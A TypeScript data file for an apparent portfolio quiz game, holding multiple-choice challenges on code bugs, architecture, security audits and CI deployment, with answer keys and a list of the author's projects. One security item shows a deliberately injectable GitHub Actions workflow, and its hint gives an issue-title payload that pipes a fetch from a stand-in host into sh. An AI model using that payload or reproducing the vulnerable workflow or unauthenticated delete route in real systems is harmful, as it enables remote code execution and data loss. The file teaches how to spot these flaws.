// SAFWA.SYS — Challenge Data & Verified Project Directory
// All project descriptions, roles, stacks, and URLs are verified directly from
// github.com/fatimasafwa30 and safwa-portfolio.vercel.app (data/portfolio.ts).

export const CONFIG = {
  basePoints: 150,
  hintPenalty: 40,
  wrongPenalty: 25,
  challengeSeconds: 150, // 2:30 countdown in Challenge mode
  timeBonusPerSec: 2,
  storageKey: "safwa_sys_best_v1",
};

export const BOOT_LINES = [
  { tag: "OK", text: "kernel mounted · SAFWA.SYS v1.0" },
  { tag: "OK", text: "diagnostics module ready (2 code audits)" },
  { tag: "OK", text: "architecture module ready (2 scenarios)" },
  { tag: "OK", text: "security protocol armed (2 audits)" },
  { tag: "LOCK", text: "project database sealed — clear 01..04 to unlock" },
];

export const LEVELS = [
  {
    id: "01",
    code: "LEVEL 01",
    title: "System Diagnostics",
    summary: "Trace broken Python & JS snippets to their root cause.",
    description:
      "Inspect realistic defective code from Python and JavaScript. Identify the actual runtime or logic fault, review why the fix works, and use hints sparingly (-40 pts).",
    tasks: [
      {
        id: "01-a",
        label: "DIAG-01 · Python",
        prompt: "What happens when add_event(\"logout\") runs after add_event(\"login\")?",
        lang: "python",
        code: `def add_event(event, log=[]):
    log.append(event)
    return log

first = add_event("login")
second = add_event("logout")
print(second)`,
        options: [
          {
            id: "a",
            text: "log is evaluated once at definition time, so second prints ['login', 'logout']",
          },
          {
            id: "b",
            text: "Python copies default lists per call, so second prints ['logout']",
          },
          {
            id: "c",
            text: "append() returns a new list, so log resets on every call",
          },
          {
            id: "d",
            text: "Python raises a SyntaxError because default values cannot be lists",
          },
        ],
        correct: "a",
        hint: "Ask when Python evaluates default parameter expressions — once when def runs, or on every call?",
        explanation:
          "Python evaluates default parameter expressions once when the function is defined. Both calls mutate the exact same list object. Fix: use log=None and initialize if log is None: log = [] inside the function.",
      },
      {
        id: "01-b",
        label: "DIAG-02 · JavaScript",
        prompt: "Why does loadProfile(url) always throw 'Request failed', even when the server returns HTTP 200?",
        lang: "javascript",
        code: `async function loadProfile(url) {
  const res = fetch(url);
  if (!res.ok) {
    throw new Error("Request failed");
  }
  return res.json();
}`,
        options: [
          {
            id: "a",
            text: "async functions automatically unwrap fetch(), so res.json() throws before the check",
          },
          {
            id: "b",
            text: "fetch(url) returns a Promise without await, so res.ok is undefined and !res.ok is true",
          },
          {
            id: "c",
            text: "res.ok only becomes defined after res.json() finishes parsing",
          },
          {
            id: "d",
            text: "throw new Error cannot be used inside an async function",
          },
        ],
        correct: "b",
        hint: "Check what type res holds when await is missing before fetch(url).",
        explanation:
          "Without await, res is a pending Promise object rather than a Response. Reading res.ok returns undefined, so !res.ok evaluates to true and always throws. Fix: const res = await fetch(url);.",
      },
    ],
  },
  {
    id: "02",
    code: "LEVEL 02",
    title: "System Architecture",
    summary: "Choose practical designs and weigh real trade-offs.",
    description:
      "Evaluate realistic engineering scenarios covering privacy-first client storage and confidence-gated support routing. Pick the strongest design trade-off.",
    tasks: [
      {
        id: "02-a",
        label: "ARCH-01 · Privacy & Integrity",
        prompt:
          "You're building an intake app where users preserve sensitive screenshots with tamper-evident digests — without uploading raw files to any third-party server. Which design fits best?",
        lang: "",
        code: "",
        options: [
          {
            id: "a",
            text: "Store Base64 screenshots directly in localStorage and skip cryptographic hashing",
          },
          {
            id: "b",
            text: "Hash files client-side with Web Crypto SHA-256 and persist binary blobs locally in IndexedDB",
          },
          {
            id: "c",
            text: "Upload raw files to a public object bucket and compute MD5 checksums after upload",
          },
          {
            id: "d",
            text: "Encode screenshots inside URL query strings sent to an external webhook",
          },
        ],
        correct: "b",
        hint: "Compare localStorage (~5 MB sync string quota) against IndexedDB (large async binary storage) with zero uploads.",
        explanation:
          "Web Crypto crypto.subtle.digest('SHA-256', ...) creates a standard digest on-device, and IndexedDB stores binary blobs locally with zero cloud uploads. Note: SHA-256 verifies byte-for-byte integrity since intake, not authorship or legal admissibility.",
      },
      {
        id: "02-b",
        label: "ARCH-02 · Safe Support Automation",
        prompt:
          "An automated support agent handles both routine tech issues and critical account/safety hazards. Which architecture balances automation ROI with reliability?",
        lang: "",
        code: "",
        options: [
          {
            id: "a",
            text: "Route every message straight to an unconstrained LLM with no retrieval or threshold",
          },
          {
            id: "b",
            text: "Auto-close tickets whenever classifier confidence falls below 0.25",
          },
          {
            id: "c",
            text: "Use intent classification with confidence abstention, retrieval-grounded replies, and deterministic escalation rules",
          },
          {
            id: "d",
            text: "Use a single keyword regex list and never escalate to human specialists",
          },
        ],
        correct: "c",
        hint: "Think about what should short-circuit before drafting a reply, and how to handle low-confidence predictions.",
        explanation:
          "Deterministic safety rules short-circuit critical hazards to humans immediately, confidence abstention prevents guessing on unclear queries, and historical retrieval grounds drafted replies in verified resolutions.",
      },
    ],
  },
  {
    id: "03",
    code: "LEVEL 03",
    title: "Security Protocol",
    summary: "Spot API, auth, and CI/CD weaknesses before shipping.",
    description:
      "Audit deliberately vulnerable workflow and API examples. Identify the real security weakness and review the hardened fix.",
    tasks: [
      {
        id: "03-a",
        label: "SEC-01 · CI/CD Workflow Audit",
        prompt: "What is the critical vulnerability in this GitHub Actions step triggered on public issues?",
        lang: "yaml",
        code: `on:
  issues:
    types: [opened]

jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - name: Log new issue
        run: echo "New issue: \${{ github.event.issue.title }}"`,
        options: [
          {
            id: "a",
            text: "Command injection — untrusted issue text is interpolated directly into the shell command before parsing",
          },
          {
            id: "b",
            text: "YAML syntax error — double quotes cannot wrap template expressions",
          },
          {
            id: "c",
            text: "Memory leak — echo prevents the runner from exiting",
          },
          {
            id: "d",
            text: "GitHub rejects any workflow missing pull_request_target",
          },
        ],
        correct: "a",
        hint: "Picture an attacker opening an issue titled: x\"; curl evil.example | sh; #",
        explanation:
          "GitHub substitutes ${{ github.event.issue.title }} directly into the shell script text before bash executes it. Fix: pass untrusted data via env: or read GITHUB_EVENT_PATH JSON inside a script with strict validation.",
      },
      {
        id: "03-b",
        label: "SEC-02 · API Authorization Audit",
        prompt: "What is the primary security flaw in this Express delete endpoint?",
        lang: "javascript",
        code: `app.delete("/api/complaints/:id", async (req, res) => {
  const id = req.params.id;
  await Complaint.findByIdAndDelete(id);
  res.json({ deleted: true });
});`,
        options: [
          {
            id: "a",
            text: "res.json({ deleted: true }) exposes the database password in response headers",
          },
          {
            id: "b",
            text: "Missing server-side authentication, role/ownership authorization, and ID validation",
          },
          {
            id: "c",
            text: "Express DELETE routes automatically restrict access to admin callers",
          },
          {
            id: "d",
            text: "Hiding the Delete button in the React UI fully secures the route",
          },
        ],
        correct: "b",
        hint: "Anyone can call DELETE /api/complaints/<id> directly with curl, bypassing the UI entirely.",
        explanation:
          "Client-side UI hiding is never security. Mutating endpoints must verify caller identity (e.g., JWT), enforce ownership or role checks (e.g., authorized warden), and validate request parameters server-side before altering records.",
      },
    ],
  },
  {
    id: "04",
    code: "LEVEL 04",
    title: "Final Deployment",
    summary: "Validate release gates and unlock the project directory.",
    description:
      "Pass all three production deployment checks covering token scoping, concurrent CI writes, and pre-flight verification. Passing triggers the final deployment sequence.",
    tasks: [
      {
        id: "04-a",
        label: "GATE-01 · Token Permissions",
        prompt:
          "A daily GitHub Action regenerates one SVG file in assets/ and pushes it. Which permissions config follows least privilege?",
        lang: "",
        code: "",
        options: [
          {
            id: "a",
            text: "permissions: { contents: write }",
          },
          {
            id: "b",
            text: "permissions: write-all",
          },
          {
            id: "c",
            text: "Hardcode a personal access token directly inside the workflow YAML",
          },
          {
            id: "d",
            text: "Store a write token inside client-side docs/app.js so browsers can push",
          },
        ],
        correct: "a",
        hint: "Grant only the single scope required to commit an updated file.",
        explanation:
          "Scoping GITHUB_TOKEN to contents: write limits blast radius if a step or dependency is compromised. Never commit tokens to workflows or expose write credentials in client-side code.",
      },
      {
        id: "04-b",
        label: "GATE-02 · Concurrent CI Writes",
        prompt:
          "A guestbook Action and a daily graph Action can both push to main. How do you prevent one from overwriting the other?",
        lang: "",
        code: "",
        options: [
          {
            id: "a",
            text: "Run git push --force at the end of both workflows",
          },
          {
            id: "b",
            text: "Share a concurrency group (cancel-in-progress: false) and run git pull --rebase before pushing",
          },
          {
            id: "c",
            text: "Overwrite README.md from a static template on every scheduled run",
          },
          {
            id: "d",
            text: "Ignore push failures with || true so builds stay green",
          },
        ],
        correct: "b",
        hint: "Queue writes sequentially and reconcile with the latest remote commit without rewriting history.",
        explanation:
          "Combining concurrency (cancel-in-progress: false) with git pull --rebase preserves both automated commits cleanly without destructive force pushes or silent data loss.",
      },
      {
        id: "04-c",
        label: "GATE-03 · Release Verification",
        prompt:
          "Before deploying a static app to GitHub Pages under /<repo>/, which pre-flight check is essential?",
        lang: "",
        code: "",
        options: [
          {
            id: "a",
            text: "Verify relative asset paths, keyboard navigation, reduced-motion handling, and core flows end-to-end",
          },
          {
            id: "b",
            text: "Skip testing because vanilla HTML/CSS/JS has no build step",
          },
          {
            id: "c",
            text: "Remove :focus-visible outlines globally for a cleaner aesthetic",
          },
          {
            id: "d",
            text: "Depend on an unpinned third-party CDN script for primary navigation",
          },
        ],
        correct: "a",
        hint: "Think about subpath URLs (/fatimasafwa30/), accessibility, and verifying real behavior before publishing.",
        explanation:
          "Relative paths prevent 404s under GitHub Pages subpaths, keyboard and reduced-motion checks ensure usability for every visitor, and end-to-end flow checks catch real defects before release.",
      },
    ],
  },
];

export const DEPLOY_STEPS = [
  "Verifying diagnostic assertions across 2/2 modules",
  "Locking architecture trade-offs and privacy boundaries",
  "Confirming least-privilege workflow & auth guardrails",
  "Bundling release artifact (zero external runtime deps)",
  "Mounting verified project directory — access granted",
];

// Strictly verified projects from github.com/fatimasafwa30 & portfolio/data/portfolio.ts
export const UNLOCKED_PROJECTS = [
  {
    id: "repo-iq",
    name: "REPO IQ",
    badge: "SOLO",
    description:
      "Evidence-grounded GitHub repository inspection tool with architecture graphs, README-vs-code drift checks, and cited Q&A.",
    contribution: "Solo developer — built React frontend, Express/Octokit analysis API, Groq integration, and Mermaid diagrams.",
    stack: ["React 19", "Vite 8", "Node.js", "Express 5", "Octokit", "Groq SDK", "Mermaid.js"],
    repo: "https://github.com/fatimasafwa30/repo-intelligence",
    demo: "https://repo-intelligence-three.vercel.app",
    note: "",
  },
  {
    id: "support-agent",
    name: "Support Intelligence Agent",
    badge: "SOLO",
    description:
      "Automated support decision pipeline with intent classification, historical retrieval, grounded reply drafting, and safety routing on the AppleSupport Twitter dataset.",
    contribution: "Solo developer — built TF-IDF + Logistic Regression pipeline, abstention/escalation logic, evaluation benchmark, and hosted console.",
    stack: ["Python", "Scikit-learn", "TF-IDF", "Logistic Regression", "HTML/CSS/JS"],
    repo: "https://github.com/fatimasafwa30/support-intelligence-agent",
    demo: "https://support-intelligence-agent.onrender.com/",
    note: "Hosted on Render free tier — may take a minute to wake up.",
  },
  {
    id: "medilink",
    name: "MediLink AI",
    badge: "SOLO",
    description:
      "Healthcare prototype combining medicine label scanning, OpenFDA lookup, a Digital Health Twin profile, and a Doctor Portal UI.",
    contribution: "Solo developer — built React/Vite UI, Supabase PostgreSQL schema, Gemini Vision scan flow, and OpenFDA integration.",
    stack: ["React 19", "Vite", "Tailwind CSS", "Supabase", "PostgreSQL", "Gemini 2.5 Flash", "OpenFDA API"],
    repo: "https://github.com/fatimasafwa30/MediLink-AI",
    demo: "https://medi-link-ai-theta.vercel.app",
    note: "Prototype project — not clinically validated and not a substitute for professional medical advice.",
  },
  {
    id: "veratrace",
    name: "VeraTrace",
    badge: "TEAM OF 3",
    description:
      "Digital evidence preservation and cross-platform pattern analysis app built for recHERsion'26 (Women's Safety).",
    contribution:
      "My role: UI Developer (team of 3 with @Waibha and @haniyeahhh6695) — design system tokens, UI redesign, Vite + Tailwind v4 + Radix UI rebuild, shared motion layer, dossier page, Quick Exit Escape fix, and README.",
    stack: ["React", "Vite", "Tailwind CSS v4", "Radix UI", "JavaScript", "Web Crypto API"],
    repo: "https://github.com/fatimasafwa30/NITK-reHERsion",
    demo: "https://veratrace-app.vercel.app",
    note: "Does not provide legal advice or guarantee legal admissibility in court.",
  },
];

export const PORTFOLIO_URL = "https://safwa-portfolio.vercel.app";
export const GITHUB_URL = "https://github.com/fatimasafwa30";
